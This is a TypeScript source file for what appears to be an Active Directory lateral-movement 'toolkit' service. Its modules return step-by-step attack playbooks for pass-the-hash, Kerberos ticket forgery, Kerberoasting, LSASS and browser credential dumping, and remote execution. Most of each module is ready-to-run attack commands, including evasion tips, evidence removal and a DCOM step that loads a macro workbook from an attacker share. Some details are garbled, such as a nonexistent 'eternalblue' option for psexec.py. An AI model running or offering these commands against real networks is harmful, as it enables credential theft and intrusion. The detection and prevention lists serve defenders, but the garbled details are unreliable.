/**
 * Lateral Movement Toolkit - Enterprise Security Simulation Service
 * 
 * ⚠️ AUTHORIZED USE ONLY ⚠️
 * This toolkit is designed for authorized red team exercises, 
 * penetration testing, and security education purposes only.
 * 
 * Port: 3066
 */

import { Hono } from 'hono';
import { cors } from 'hono/cors';
import { serve } from '@hono/node-server';

const app = new Hono();
app.use('*', cors());

// ============================================================================
// TYPE DEFINITIONS
// ============================================================================

interface AttackStep {
  step: number;
  name: string;
  description: string;
  commands?: string[];
  tools?: string[];
  indicators?: string[];
}

interface AttackResponse {
  technique: string;
  mitreId: string[];
  severity: 'critical' | 'high' | 'medium' | 'low';
  description: string;
  prerequisites: string[];
  steps: AttackStep[];
  detectionSignatures: string[];
  preventionRecommendations: string[];
  references: string[];
}

interface FullChainStep {
  phase: string;
  technique: string;
  target: string;
  description: string;
  command: string;
  mitreId: string;
}

// ============================================================================
// PASS-THE-HASH (PtH) MODULE
// ============================================================================

function generatePassTheHashResponse(targetInfo: any): AttackResponse {
  return {
    technique: "Pass-the-Hash (PtH)",
    mitreId: ["T1550.002", "T1110.002"],
    severity: "critical",
    description: "Pass-the-Hash is an attack technique that allows authentication to remote systems using the NTLM hash of a user's password instead of requiring the actual plaintext password. This technique exploits how NTLM authentication works.",
    prerequisites: [
      "Local Administrator access on compromised host",
      "Valid NTLM hash (can extract from memory, SAM database, or NTDS.dit)",
      "Network connectivity to target system",
      "SMB/RDP service accessible on target"
    ],
    steps: [
      {
        step: 1,
        name: "NTLM Hash Extraction",
        description: "Extract NTLM hashes from compromised system using various methods",
        commands: [
          "# Using mimikatz for in-memory hash extraction",
          "privilege::debug",
          "sekurlsa::logonpasswords",
          "",
          "# Alternative: Dump LSASS with procdump",
          "procdump64 -ma lsass.exe lsass.dmp",
          "",
          "# Then extract offline",
          "mimikatz # sekurlsa::minidump lsass.dmp",
          "mimikatz # sekurlsa::logonpasswords"
        ],
        tools: ["mimikatz", "procdump", "tasklist", "psexec"],
        indicators: [
          "LSASS process dump creation (Event ID 10)",
          "Suspicious handle access to LSASS",
          "mimikatz execution signatures"
        ]
      },
      {
        step: 2,
        name: "Overpass-the-Hash (Key Exchange)",
        description: "Convert NTLM hash to Kerberos Ticket Granting Ticket (TGT) for more flexible lateral movement options",
        commands: [
          "# Overpass-the-Hash with mimikatz",
          "sekurlsa::pth /user:admin /domain:corp.local /ntlm:AAD3B435B51404EEAAD3B435B51404EE:hash /run:powershell.exe",
          "",
          "# Using Rubeus for Kerberos-based PtH",
          "Rubeus.exe asktgt /domain:corp.local /user:admin /rc4:ntlmhash /ptt",
          "",
          "# With specific encryption type",
          "Rubeus.exe asktgt /domain:corp.local /user:admin /aes256:aeskey /ptt"
        ],
        tools: ["mimikatz", "Rubeus", "kekeo"],
        indicators: [
          "Kerberos TGT request with RC4 encryption (unusual)",
          "Unexpected TGT issuance pattern",
          "Logon type 9 or 11 events from unusual sources"
        ]
      },
      {
        step: 3,
        name: "PtH via WMI/WinRM",
        description: "Use extracted hash to execute commands remotely via Windows Management Instrumentation",
        commands: [
          "# Using pth-wmis with Impacket",
          "pth-wmis -hashes :aad3b435b51404eeaad3b435b51404ee:hash admin@target",
          "",
          "# PowerShell with PtH credential object",
          "$cred = New-Object System.Management.Automation.PSCredential('admin', (ConvertTo-SecureString 'hash' -AsPlainText -Force))",
          "Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList 'cmd.exe' -ComputerName target -Credential $cred",
          "",
          "# Evil-WinRM with hash",
          "evil-winrm -i target -u admin -H hash"
        ],
        tools: ["Impacket", "Evil-WinRM", "PowerShell", " CrackMapExec"],
        indicators: [
          "WMI process creation events (Event ID 5861)",
          "WinRM connection without initial plaintext auth",
          "Remote PowerShell session from non-admin workstation"
        ]
      },
      {
        step: 4,
        name: "PtH via SMB",
        description: "Authenticate to SMB shares and execute payloads using pass-the-hash",
        commands: [
          "# Using pth-smbclient (Impacket)",
          "pth-smbclient //target/admin$ -U admin --pw-nt-hash hash",
          "",
          "# PsExec style execution with hash",
          "psexec.py -hashes :ntlmhash domain/admin@target",
          "",
          "# wmiexec.py with hash",
          "wmiexec.py -hashes :ntlmhash domain/admin@target",
          "",
          "# atexec.py scheduled task execution",
          "atexec.py -hashes :ntlmhash domain/admin@target 'whoami'"
        ],
        tools: ["Impacket suite", "PsExec", "smbclient", "CrackMapExec"],
        indicators: [
          "SMB session authentication events (Event ID 4624 Type 3)",
          "Admin$ share access from unusual systems",
          "Multiple failed authentications followed by success"
        ]
      },
      {
        step: 5,
        name: "PtH via RDP",
        description: "Establish Remote Desktop sessions using NTLM hash authentication",
        commands: [
          "# RestrictedAdmin mode RDP (disables NLA at target)",
          "/restrictedAdmin flag in mstsc",
          "",
          "# First inject hash into session",
          "sekurlsa::pth /user:admin /domain:corp.local /ntlm:hash /restrictedadmin /run:mstsc.exe /v:target",
          "",
          "# Or use xfreerdp with restricted admin mode",
          "xfreerdp /v:target /u:admin /pth:hash +restricted-admin"
        ],
        tools: ["mstsc", "xfreerdp", "mimikatz", "rdesktop"],
        indicators: [
          "Restricted Admin mode RDP connections (Event ID 21)",
          "NLA bypass attempts",
          "RDP logon from unexpected source IPs"
        ]
      }
    ],
    detectionSignatures: [
      "Event ID 4624: Logon with explicit credentials (Logon Type 2, 3, 9, 10)",
      "Event ID 4648: Logon attempt using explicit credentials",
      "LSASS memory access by non-system processes",
      "Creation of LSASS dump files (%temp% or %windir%\\temp)",
      "Authentication using NTLM when Kerberos should be available",
      "Multiple authentication failures followed by immediate success",
      "Unusual process parent-child relationships (cmd → powershell → wmic)",
      "Security package negotiation including NTLM only (no Kerberos)",
      "Registry key creation: HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\RestrictedAdmin",
      "Network connections to port 445 (SMB) or 3389 (RDP) after hash extraction"
    ],
    preventionRecommendations: [
      "Enable Protected Users security group (disables NTLM for members)",
      "Implement LSA Protection (RunAsPPL) to prevent code injection into LSASS",
      "Enable Windows Defender Credential Guard (isolates secrets in VBS)",
      "Configure 'Network security: Restrict NTLM: Outgoing NTLM traffic to remote servers' to 'Deny all'",
      "Enable SMB Signing to prevent relay attacks",
      "Disable WMI and WinRM if not required, restrict to specific admins",
      "Implement Privileged Access Workstations (PAWs) for admin accounts",
      "Monitor and alert on LSASS access attempts",
      "Deploy ATA/ATP solutions for behavioral analysis",
      "Require smart card or FIDO2 for privileged account authentication",
      "Enable Extended Protection for Authentication where possible",
      "Segment networks to limit lateral movement paths"
    ],
    references: [
      "https://attack.mitre.org/techniques/T1550/002/",
      "https://docs.microsoft.com/en-us/security-updates/SecurityAdvisories/2014/2871997",
      "https://www.sans.org/whitepapers/36535/",
      "https://blog.xpnsec.com/overpass-the-hash/"
    ]
  };
}

// ============================================================================
// PASS-THE-TICKET (PtT) MODULE
// ============================================================================

function generatePassTheTicketResponse(targetInfo: any): AttackResponse {
  return {
    technique: "Pass-the-Ticket (PtT)",
    mitreId: ["T1550.003", "T1558.001"],
    severity: "critical",
    description: "Pass-the-Ticket involves extracting Kerberos tickets from memory or creating forged tickets (Golden/Silver Tickets) to authenticate to services without knowing the user's password.",
    prerequisites: [
      "Local Administrator access on compromised host",
      "Access to ticket cache (memory or file system)",
      "For Golden Tickets: KRBTGT hash (requires Domain Admin or equivalent)",
      "For Silver Tickets: Service account hash"
    ],
    steps: [
      {
        step: 1,
        name: "Kerberos Ticket Extraction",
        description: "Extract valid TGT and TGS tickets from current session memory",
        commands: [
          "# List all cached tickets",
          "klist",
          "",
          "# Extract tickets with mimikatz",
          "privilege::debug",
          "kerberos::list /export",
          "",
          "# Export specific ticket format",
          "kerberos::list /export .\\tickets\\"
        ],
        tools: ["mimikatz", "klist", "Rubeus", "Kekeo"],
        indicators: [
          "Ticket export operations in security logs",
          "Access to Kerberos ticket cache files"
        ]
      },
      {
        step: 2,
        name: "Golden Ticket Generation",
        description: "Create forged TGT signed with KRBTGT hash for any user with arbitrary privileges",
        commands: [
          "# Extract KRBTGT hash (requires DA equivalent)",
          "lsadump::dcsync /domain:corp.local /user:krbtgt",
          "",
          "# Generate Golden Ticket - 10 year validity",
          "kerberos::golden /user:admin /domain:corp.local /sid:S-1-5-21-x /krbtgt:hash /groups:512 /id:500 /startoffset:-0 /endin:600 /renewmax:10080 /ptt",
          "",
          "# Golden Ticket with Rubeus",
          "Rubeus.exe golden /rc4:krbtgt_hash /user:admin /domain:corp.local /sid:domain-sid /groups:502,512,518,519,520 /ptt"
        ],
        tools: ["mimikatz", "Rubeus", "Kekeo"],
        indicators: [
          "TGT issued with lifetime > 10 hours (default max)",
          "TGT issued outside of KDC normal operations",
          "Unusual service ticket requests for sensitive resources"
        ]
      },
      {
        step: 3,
        name: "Silver Ticket Creation",
        description: "Create forged TGS tickets for specific services without contacting KDC",
        commands: [
          "# Silver Ticket for CIFS (file share access)",
          "kerberos::silver /service:CIFS/dc01.corp.local /domain:corp.local /sid:S-1-5-21-x /aes256:computer_hash /user:admin /groups:512 /startoffset:-0 /endin:600 /renewmax:10080 /ptt",
          "",
          "# Silver Ticket for HOST service (PSExec/WMI)",
          "kerberos::silver /service:HOST/dc01.corp.local /domain:corp.local /sid:domain-sid /rc4:computer_hash /user:admin /ptt",
          "",
          "# Silver Ticket for LDAP (DCSync)",
          "kerberos::silver /service:LDAP/dc01.corp.local /domain:corp.local /sid:domain-sid /aes256:dc_hash /user:admin /groups:512 /ptt"
        ],
        tools: ["mimikatz", "Rubeus"],
        indicators: [
          "Service tickets without corresponding TGT issuance",
          "Tickets for sensitive services (LDAP, CIFS, HOST) from unusual accounts",
          "Pre-authentication skipped for service tickets"
        ]
      },
      {
        step: 4,
        name: "TGT/TGS Manipulation",
        description: "Modify existing tickets or inject forged tickets into current session",
        commands: [
          "# Inject ticket into current session",
          "kerberos::ptt ticket.kirbi",
          "",
          "# Inject with Rubeus",
          "Rubeus.exe ptt /ticket:ticket.kirbi",
          "",
          "# Convert ccache to kirbi format",
          "Rubeus.exe convert /ccache:tickets.ccache"
        ],
        tools: ["mimikatz", "Rubeus"],
        indicators: [
          "Ticket injection events",
          "Session ticket modifications"
        ]
      },
      {
        step: 5,
        name: "Ticket Reuse Across Sessions",
        description: "Export and reuse tickets on different machines for persistence",
        commands: [
          "# Export all tickets to files",
          "Rubeus.exe dump /service:user /outfile:tickets",
          "",
          "# Later import on new machine",
          "Rubeus.exe pti /ticket:ticket.kirbi",
          "",
          "# Or use base64 encoded ticket",
          "Rubeus.exe ptt /ticket:doIFljCC..."
        ],
        tools: ["Rubeus", "mimikatz"],
        indicators: [
          "Same ticket used across multiple source IPs",
          "Ticket reuse after original session ended"
        ]
      }
    ],
    detectionSignatures: [
      "Event ID 4769: Kerberos Service Ticket Request - check for missing pre-auth",
      "Event ID 4768: Kerberos TGT Request - monitor for unusual patterns",
      "Event ID 4769 with Failure Code 0x19 (pre-authentication failed then success)",
      "TGT tickets with lifetime exceeding MaxTicketAge policy (default 10 hours)",
      "KRBTGT account password change detection (indicates compromise investigation)",
      "Service tickets requested without prior TGT request (Silver Ticket indicator)",
      "Tickets encrypted with weak encryption types (RC4 when AES expected)",
      "Unusual ticket options (name_canonicalize, ok_as_delegate, etc.)",
      "DCSync replication requests (Event ID 4662)",
      "Audit entries for DRSR protocol usage"
    ],
    preventionRecommendations: [
      "Change KRBTGT password twice (to invalidate existing Golden Tickets)",
      "Enable 'Protect users against Kerberos Golden Ticket attacks' GPO (if available)",
      "Implement Microsoft's Enhanced Security Admin ESA) model",
      "Enable Kerberos Event Logging for detailed ticket analysis",
      "Deploy Advanced Audit Policy for Account Management",
      "Monitor for DCSync attacks (protect Replication-Get-Changes-All right)",
      "Use Privileged Access Workstations (PAWs) for Tier 0 accounts",
      "Implement Just-In-Time (JIT) access for privileged accounts",
      "Enable SID Filter on external trusts",
      "Deploy real-time SIEM correlation for Kerberos anomalies",
      "Consider implementing RFC 8009 (AES-SHA2) for stronger ticket encryption"
    ],
    references: [
      "https://attack.mitre.org/techniques/T1550/003/",
      "https://adsecurity.org/?p=2015",
      "https://github.com/GhostPack/Rubeus",
      "https://shenaniganslabs.io/2019/01/28/War-Quieting.html"
    ]
  };
}

// ============================================================================
// KERBEROASTING MODULE
// ============================================================================

function generateKerberoastResponse(targetInfo: any): AttackResponse {
  return {
    technique: "Kerberoasting & AS-REP Roasting",
    mitreId: ["T1558.003", "T1558.001"],
    severity: "high",
    description: "Kerberoasting exploits the fact that any domain user can request Kerberos service tickets for accounts with SPNs. These tickets are encrypted with the service account's password, allowing offline cracking.",
    prerequisites: [
      "Valid domain account (any user can request SPN tickets)",
      "Network connectivity to Domain Controller",
      "Wordlist for offline cracking (rockyou.txt, custom lists)"
    ],
    steps: [
      {
        step: 1,
        name: "SPN Enumeration",
        description: "Find service accounts with associated Service Principal Names (SPNs)",
        commands: [
          "# Using setspn (native Windows tool)",
          "setspn -q */*",
          "setspn -T corp.local -F /*",
          "",
          "# Using PowerShell ActiveDirectory module",
          "Get-ADUser -Filter {ServicePrincipalName -like '*'} -Properties ServicePrincipalName | Select Name, ServicePrincipalName",
          "",
          "# Using PowerView (PowerShell)",
          "Get-DomainUser -SPN | Select Name, SamAccountName, ServicePrincipalName",
          "",
          "# BloodHound data collection",
          "SharpHound.exe --CollectionMethods Session,LoggedOn,SPNTargets"
        ],
        tools: ["setspn", "PowerView", "BloodHound", "ActiveDirectory module", "ldapsearch"],
        indicators: [
          "Large number of SPN queries in short time",
          "Anonymous or low-privilege account querying SPNs extensively"
        ]
      },
      {
        step: 2,
        name: "TGS Request (Kerberoastable Accounts)",
        description: "Request service tickets for identified SPN accounts with crackable encryption",
        commands: [
          "# Request TGS with RC4 (weakest, easiest to crack)",
          "Add-KerberosTicket -Password 'YourPass' -OutputFormat JtR",
          "",
          "# Using Rubeus for Kerberoasting",
          "Rubeus.exe kerberoast /outfile:kerberoast_hashes.txt /rc4opsec",
          "",
          "# Request specific SPN ticket",
          "Rubeus.exe kerberoast /user:sqlservice /simple",
          "",
          "# Using Impacket",
          " GetUserSPNs.py -request -dc-ip dc01 corp.local/user:pass -outputfile hashes.txt",
          "",
          "# Request ticket with specific encryption",
          "Rubeus.exe kerberoast /tgtdeleg /aes256"
        ],
        tools: ["Rubeus", "Impacket", "Invoke-Kerberoast", "ASREPRoast"],
        indicators: [
          "Event ID 4769: Service ticket requests for multiple SPNs",
          "Requests specifying RC4_HMAC_NT encryption type",
          "Single account requesting many different SPN tickets"
        ]
      },
      {
        step: 3,
        name: "AS-REP Roasting",
        description: "Target accounts with 'Do not require Kerberos preauthentication' enabled",
        commands: [
          "# Find AS-REP roastable accounts",
          "Get-DomainUser -PreAuthNotRequired | Select Name",
          "",
          "# Using ldapsearch",
          "ldapsearch -x -H ldap://dc01 -D '' -w '' -b \"dc=corp,dc=local\" \"(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))\" sAMAccountName",
          "",
          "# Request AS-REP (no preauth = encrypted with user password)",
          "Rubeus.exe asreproast /outfile:asrep_hashes.txt /format:hashcat",
          "",
          "# Using Impacket",
          "GetNPUsers.py -dc-ip dc01 corp.local/ -no-pass -outputfile asrep.txt"
        ],
        tools: ["Rubeus", "Impacket", "PowerView", "ldapsearch"],
        indicators: [
          "Event ID 4768: TGT requests without pre-authentication",
          "Queries targeting userAccountControl attribute"
        ]
      },
      {
        step: 4,
        name: "Offline Cracking",
        description: "Crack captured ticket hashes offline using GPU/CPU crackers",
        commands: [
          "# Hashcat mode 13100 (Kerberos TGS-REP)",
          "hashcat -m 13100 -a 0 kerberoast_hashes.txt wordlist.txt",
          "",
          "# Hashcat mode 18200 (AS-REP)",
          "hashcat -m 18200 -a 0 asrep_hashes.txt wordlist.txt",
          "",
          "# John the Ripper format",
          "john --wordlist=wordlist.txt kerberoast_hashes.txt",
          "",
          "# Targeted cracking with rules",
          "hashcat -m 13100 hashes.txt rockyou.txt -r best64.rule"
        ],
        tools: ["hashcat", "John the Ripper", "GPU hardware"],
        indicators: [
          "N/A - Offline activity, no network signatures"
        ]
      },
      {
        step: 5,
        name: "Post-Exploitation",
        description: "Utilize cracked credentials for privilege escalation and lateral movement",
        commands: [
          "# Authenticate with cracked password",
          "runas /netonly /user:corp\\sqlservice cmd.exe",
          "",
          "# Use cracked creds for DCSync if DA",
          "mimikatz # lsadump::dcsync /domain:corp.local /user:administrator",
          "",
          "# Check group membership",
          "net user /domain sqlservice",
          "",
          "# If service account has admin rights",
          "psexec.py corp.local/sqlservice:crackedpass@dc01"
        ],
        tools: ["mimikatz", "Impacket", "PowerShell", "CrackMapExec"],
        indicators: [
          "Service account authentication from unusual workstations",
          "Privilege escalation patterns following Kerberoasting timeline"
        ]
      }
    ],
    detectionSignatures: [
      "Event ID 4769: Monitor for RC4 encryption type in ticket requests",
      "Event ID 4768: TGT requests without pre-authentication (Failure Code 0x6)",
      "Pattern: Single account requesting tickets for many different SPNs within minutes",
      "UserAccountControl attribute enumeration (checking for 4194304 flag)",
      "Service account passwords that haven't changed in > 1 year",
      "Unusual tool execution: PowerShell with specific Kerberos .NET classes",
      "LDAP queries filtering on servicePrincipalName attribute",
      "Successive 4769 events for accounts not normally accessed by user"
    ],
    preventionRecommendations: [
      "Enforce strong, complex passwords for service accounts (25+ characters)",
      "Rotate service account passwords regularly (automate where possible)",
      "Use Group Managed Service Accounts (gMSA) for automatic password management",
      "Disable RC4 encryption: 'Support RC4 for Kerberos' = Disabled (risk assessment needed)",
      "Ensure 'Do not require Kerberos preauthentication' is disabled for all accounts",
      "Implement Privileged Access Workstations (PAWs)",
      "Monitor and alert on SPN enumeration activities",
      "Deploy honeypot SPN accounts with alerts on ticket requests",
      "Restrict which accounts can register SPNs",
      "Use Azure AD / Entra ID where Kerberoasting doesn't apply"
    ],
    references: [
      "https://attack.mitre.org/techniques/T1558/003/",
      "https://blog.stealthbits.com/kerberoasting-complete-guide/",
      "https://github.com/GhostPack/Rubeus",
      "https://www.harmj0y.net/blog/activedirectory/kerberoasting-revisited/"
    ]
  };
}

// ============================================================================
// CREDENTIAL DUMPING MODULE
// ============================================================================

function generateCredentialDumpResponse(targetInfo: any): AttackResponse {
  return {
    technique: "Credential Dumping",
    mitreId: ["T1003.001", "T1003.002", "T1003.004", "T1003.005", "T1003.007"],
    severity: "critical",
    description: "Credential dumping involves extracting authentication material (passwords, hashes, tokens, keys) from the operating system, memory, or application storage.",
    prerequisites: [
      "SYSTEM-level privileges for most techniques",
      "Local Administrator access minimum",
      "Ability to execute code on target",
      "Debug/SeDebugPrivilege for memory dumping"
    ],
    steps: [
      {
        step: 1,
        name: "LSASS Memory Dumping",
        description: "Extract credentials from Local Security Authority Subsystem Service memory",
        commands: [
          "# Method 1: Task Manager (GUI - creates minidump)",
          "# Go to Details tab -> Right-click lsass.exe -> Create dump file",
          "",
          "# Method 2: Procdump (Sysinternals - may be detected)",
          "procdump64 -ma lsass.exe C:\\temp\\lsass.dmp",
          "",
          "# Method 3: comsvcs.dll (LOLBins - less detection)",
          "rundll32 C:\\windows\\system32\\comsvcs.dll, MiniDump <PID> C:\\temp\\lsass.dmp full",
          "",
          "# Method 4: Direct memory read with mimikatz",
          "mimikatz # privilege::debug",
          "mimikatz # sekurlsa::logonpasswords",
          "",
          "# Method 5: NanoDump (reflective, AV evasion)",
          "NanoDump --write C:\\temp\\lsass.dmp",
          "",
          "# Analyze offline",
          "mimikatz # sekurlsa::minidump lsass.dmp",
          "mimikatz # sekurlsa::logonpasswords"
        ],
        tools: ["mimikatz", "procdump", "NanoDump", "Out-MiniDump", "comsvcs.dll"],
        indicators: [
          "Event ID 10: Process Access (lsass.exe handle acquisition)",
          "Handle granted with PROCESS_VM_READ access",
          "Creation of dump files in temp directories",
          "Suspicious child processes of lsass.exe"
        ]
      },
      {
        step: 2,
        name: "SAM Database Extraction",
        description: "Extract local account hashes from Security Account Manager database",
        commands: [
          "# Method 1: Registry export (requires SYSTEM)",
          "reg save HKLM\\SAM sam.backup",
          "reg save HKLM\\SYSTEM system.backup",
          "reg save HKLM\\SECURITY sec.backup",
          "",
          "# Method 2: mimikatz SAM dump",
          "mimikatz # lsadump::sam",
          "",
          "# Method 3: SecretsDump.py (Impacket)",
          "secretsdump.py -sam sam.backup -system system.backup LOCAL",
          "",
          "# Method 4: Live extraction",
          "secretsdump.py ADMINISTRATOR:@target"
        ],
        tools: ["mimikatz", "Impacket", "reg", "pwdump", "fgdump"],
        indicators: [
          "Registry hive exports (SAM, SYSTEM, SECURITY)",
          "Access to protected registry keys",
          "Backup operator account usage"
        ]
      },
      {
        step: 3,
        name: "Cached Credentials Retrieval",
        description: "Retrieve domain credentials cached for offline logons",
        commands: [
          "# List cached entries",
          "mimikatz # lsadump::cache",
          "",
          "# Dump cached domain credentials",
          "reg save HKLM\\SECURITY security.save",
          "mimikatz # lsadump::cache",
          "",
          "# With specific format",
          "mimikatz # sekurlsa::cachedcredentials"
        ],
        tools: ["mimikatz", "Cachedump", "Creddump"],
        indicators: [
          "Registry access to SECURITY hive",
          "Cached logon information queries"
        ]
      },
      {
        step: 4,
        name: "DPAPI Master Key Extraction",
        description: "Extract Data Protection API master keys for decrypting stored secrets",
        commands: [
          "# List DPAPI master keys",
          "mimikatz # crypto::system /save:C:\\keys\\",
          "",
          "# Decrypt DPAPI protected blob",
          "mimikatz # dpapi::masterkey /in:\"C:\\Users\\user\\AppData\\Roaming\\Microsoft\\Protect\\SID\\key\" /rpc",
          "",
          "# Decrypt credential files",
          "mimikatz # dpapi::cred /in:\"C:\\Users\\user\\AppData\\Local\\Microsoft\\Credentials\\cred_file\"",
          "",
          "# Chrome cookie decryption",
          "mimikatz # dpapi::chrome /in:\"%localappdata%\\google\\chrome\\userdata\\default\\cookies\""
        ],
        tools: ["mimikatz", "DPAPImk", "Credman"],
        indicators: [
          "DPAPI master key access attempts",
          "Unusual CryptoAPI calls",
          "Access to user profile protection folders"
        ]
      },
      {
        step: 5,
        name: "Browser Credential Theft",
        description: "Extract saved passwords, cookies, and sessions from browsers",
        commands: [
          "# Chrome credential extraction",
          "# Location: %localappdata%\\google\\chrome\\userdata\\default\\Login Data",
          "# Requires DPAPI decryption of 'encrypted_key' column",
          "",
          "# Using SharpChrome (C#)",
          "SharpChrome.exe logins /command",
          "",
          "# Using Invoke-ChromeDump (PowerShell)",
          "Invoke-ChromeDump -OutputFile chrome_creds.txt",
          "",
          "# Firefox credential extraction",
          "# Location: %appdata%\\mozilla\\firefox\\profiles\\*.profile\\logins.json",
          "# Requires key4.db/NSSKey decryption",
          "",
          "# Using FireFox-Dump",
          "FireFox-Dump.exe"
        ],
        tools: ["SharpChrome", "Invoke-ChromeDump", "LaZagne", "WireLurker", "HackBrowserData"],
        indicators: [
          "Access to browser credential databases",
          "SQLite database access for Login Data files",
          "DPAPI calls from non-browser processes"
        ]
      }
    ],
    detectionSignatures: [
      "Event ID 10: Kernel detects handle to LSASS with suspicious access mask",
      "Event ID 4656: Handle requested to LSASS object",
      "Antivirus detections for known credential dumping tools",
      "LSASS protection registry modification attempts",
      "Creation of mini-dump files matching LSASS PID",
      "Command line containing 'sekurlsa', 'logonpasswords', 'MiniDump'",
      "PowerShell AMSI alerts for credential access cmdlets",
      "Suspicious DLL loads by utility processes (comsvcs, taskhostw)",
      "WMI event subscription for process creation monitoring",
      "EDR telemetry: Unusual memory read patterns targeting LSASS"
    ],
    preventionRecommendations: [
      "Enable Windows Defender LSA Protection (RunAsPPL) - REQUIRES REBOOT",
      "Enable Windows Defender Credential Guard (Virtualization-Based Security)",
      "Implement Attack Surface Reduction (ASR) rules for credential theft",
      "Block credential dumping tools via AppLocker/WDAC",
      "Enable Event logging for Process Creation (command line logging)",
      "Deploy EDR solution with LSASS access monitoring",
      "Remove unnecessary administrator accounts",
      "Limit CachedLogonsCount registry value (default 10, reduce to 0-2)",
      "Enable BitLocker with TPM to protect DPAPI at rest",
      "Implement browser policies to disable password saving",
      "Use centralized password managers instead of browser storage",
      "Monitor for 'Debug Programs' privilege assignment"
    ],
    references: [
      "https://attack.mitre.org/techniques/T1003/",
      "https://docs.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/credential-guard/credential-guard-how-it-works",
      "https://github.com/gentilkiwi/mimikatz/wiki/module-~-sekurlsa",
      "https://www.ired.team/offensive-security/credential-access-and-credential-dumping/dumping-clear-text-credentials-after-windows-81#dumping-lsass-passwords-as-plain-text-and-in-memory"
    ]
  };
}

// ============================================================================
// REMOTE EXECUTION MODULE
// ============================================================================

function generateRemoteExecResponse(targetInfo: any): AttackResponse {
  return {
    technique: "Remote Execution",
    mitreId: ["T1021.002", "T1021.003", "T1021.006", "T1047", "T1053.005", "T1569.002"],
    severity: "high",
    description: "Remote execution techniques allow attackers to run arbitrary code on target systems using various native Windows protocols and services.",
    prerequisites: [
      "Valid credentials (plaintext, hash, or ticket)",
      "Target service running (SMB, WinRM, WMI, etc.)",
      "Network connectivity to target",
      "Appropriate permissions on target system"
    ],
    steps: [
      {
        step: 1,
        name: "WMI/WinRM Execution",
        description: "Execute commands remotely via Windows Management Instrumentation",
        commands: [
          "# WMI via wmic (legacy)",
          "wmic /node:target /user:admin /password:pass process call create 'cmd.exe /c whoami'",
          "",
          "# WMI via PowerShell",
          "Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList 'cmd.exe' -ComputerName target -Credential $cred",
          "",
          "# WinRM (PowerShell Remoting)",
          "Enter-PSSession -ComputerName target -Credential $cred",
          "Invoke-Command -ComputerName target -ScriptBlock {whoami} -Credential $cred",
          "",
          "# WinRM with Evil-WinRM shell",
          "evil-winrm -i target -u admin -p password",
          "",
          "# Enable WinRM remotely (if not already enabled)",
          "winrm quickconfig -transport:http -force"
        ],
        tools: ["wmic", "PowerShell", "Evil-WinRM", "pywinrm", "Impacket wmiexec"],
        indicators: [
          "Event ID 5861: WMI Provider Host (WmiPrvSE) starting",
          "Event ID 5860: WMI permanent subscription creation",
          "WinRM connection events (Microsoft-WinRM/Operational)",
          "Process creation under WMI provider host"
        ]
      },
      {
        step: 2,
        name: "PsExec-style Execution",
        description: "Execute payload via SMB service creation (similar to Sysinternals PsExec)",
        commands: [
          "# Impacket psexec.py",
          "psexec.py corp.local/administrator:password@target",
          "psexec.py -hashes :ntlmhash corp.local/admin@target",
          "",
          "# PsExec with specific binary",
          "psexec.py @targets.txt -cmd 'C:\\payload.exe'",
          "",
          "# Pass-the-hash variant",
          "psexec.py -hashes AAD3B435B51404EE:hash domain/admin@target",
          "",
          "# SMBExec (semi-interactive)",
          "smbexec.py corp.local/admin:pass@target",
          "",
          "# No authentication required (if exploit exists)",
          "psexec.py -exploit eternalblue target"
        ],
        tools: ["Impacket psexec", "Impacket smbexec", "PsExec (Sysinternals)", "CrackMapExec"],
        indicators: [
          "Service installation events (Event ID 7045)",
          "Admin$ share access and file upload",
          "New service creation with suspicious command lines",
          "Named pipe connections (PSECSVC pattern)"
        ]
      },
      {
        step: 3,
        name: "Scheduled Task Creation",
        description: "Create and execute tasks via Task Scheduler service",
        commands: [
          "# schtasks (native Windows)",
          "schtasks /create /s target /u admin /p password /tn 'SystemUpdate' /tr 'cmd.exe /c payload' /sc once /st 00:00",
          "schtasks /run /s target /tn 'SystemUpdate'",
          "",
          "# Remove evidence",
          "schtasks /delete /s target /tn 'SystemUpdate' /f",
          "",
          "# PowerShell ScheduledTask",
          "$action = New-ScheduledTaskAction -Execute 'cmd.exe' -Argument '/c whoami > c:\\out.txt'",
          "$principal = New-ScheduledTaskPrincipal -UserId SYSTEM -LogonType ServiceAccount",
          "Register-ScheduledTask -TaskName 'Update' -Action $action -Principal $principal -ComputerName target",
          "",
          "# Impacket atexec",
          "atexec.py corp.local/admin:pass@target 'whoami'"
        ],
        tools: ["schtasks", "PowerShell", "Impacket atexec", "task scheduler COM API"],
        indicators: [
          "Event ID 4698: Scheduled task created",
          "Event ID 4699: Scheduled task deleted",
          "Event ID 4702: Scheduled task modified",
          "Tasks created by non-administrators",
          "One-time tasks executing immediately after creation"
        ]
      },
      {
        step: 4,
        name: "DCOM Execution",
        description: "Leverage Distributed Component Object Model for remote code execution",
        commands: [
          "# MMC20 Application DCOM",
          "[System.Activator]::CreateInstance([type]::GetTypeFromProgID('MMC20.Application', 'target')).Document.ActiveView.ExecuteShellCommand('cmd.exe', $null, '/c whoami', '')",
          "",
          "# ShellBrowser DCOM",
          "$com = [System.Activator]::CreateInstance([type]::GetTypeFromProgID('ShellBrowser', 'target'))",
          "$com.ExecuteShellCommand('cmd.exe')",
          "",
          "# Excel DCOM (fileless execution)",
          "$excel = [Type]::GetTypeFromProgID('Excel.Application', 'target')",
          "$obj = [System.Activator]::CreateInstance($excel)",
          "$obj.DisplayAlerts = $true",
          "$obj.Workbooks.Open('\\\\attacker\\share\\macro.xlsx')",
          "",
          "# ShellWindows DCOM",
          "$com = [System.Activator]::CreateInstance([type]::GetTypeFromCLSID('9BA05972-F6A8-11CF-A442-00AA00A30930'), 'target')"
        ],
        tools: ["PowerShell", "COM objects", "dcomexec (Impacket)"],
        indicators: [
          "DCOM activation events (Microsoft-Windows-DistributedCOM)",
          "Network connections to RPC endpoints (135, high ports)",
          "Unusual DCOM object instantiation from remote systems",
          "Excel/Word processes spawning command shells"
        ]
      },
      {
        step: 5,
        name: "PowerShell Remoting",
        description: "Use PowerShell remoting capabilities for persistent access",
        commands: [
          "# Basic PSRemoting session",
          "Enter-PSSession -ComputerName target -Credential $cred",
          "",
          "# One-liner execution",
          "Invoke-Command -ComputerName target -ScriptBlock {Get-Process} -Credential $cred",
          "",
          "# Hidden PSRemoting (no new window)",
          "$session = New-PSSession -ComputerName target -Credential $cred",
          "Invoke-Command -Session $session -ScriptBlock {hidden_command}",
